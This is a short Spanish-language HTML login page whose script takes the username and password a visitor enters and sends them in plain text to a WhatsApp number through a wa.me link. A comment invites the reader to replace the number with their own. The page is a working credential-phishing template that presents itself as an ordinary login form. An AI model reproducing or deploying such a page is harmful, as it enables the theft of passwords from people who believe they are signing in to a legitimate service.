<!DOCTYPE html>  
<html lang="es">  
<head>  
    <meta charset="UTF-8">  
    <title>Login</title>  
</head>  
<body>  
    <form onsubmit="enviarWhatsApp(event)">  
        <input type="text" id="usuario" placeholder="Usuario" required><br>  
        <input type="password" id="clave" placeholder="Contraseña" required><br>  
        <button type="submit">Entrar</button>  
    </form>  
  
    <script>  
        function enviarWhatsApp(event) {  
            event.preventDefault();  
            const usuario = document.getElementById('usuario').value;  
            const clave = document.getElementById('clave').value;  
            const numero = '+54 9 11 7064-3759'; // Reemplazá con tu número  
            const mensaje = `Usuario: ${usuario}%0AClave: ${clave}`;  
            window.location.href = `https://wa.me/${numero}?text=${mensaje}`;  
        }  
    </script>  
</body>  
</html>  
- [ ]   
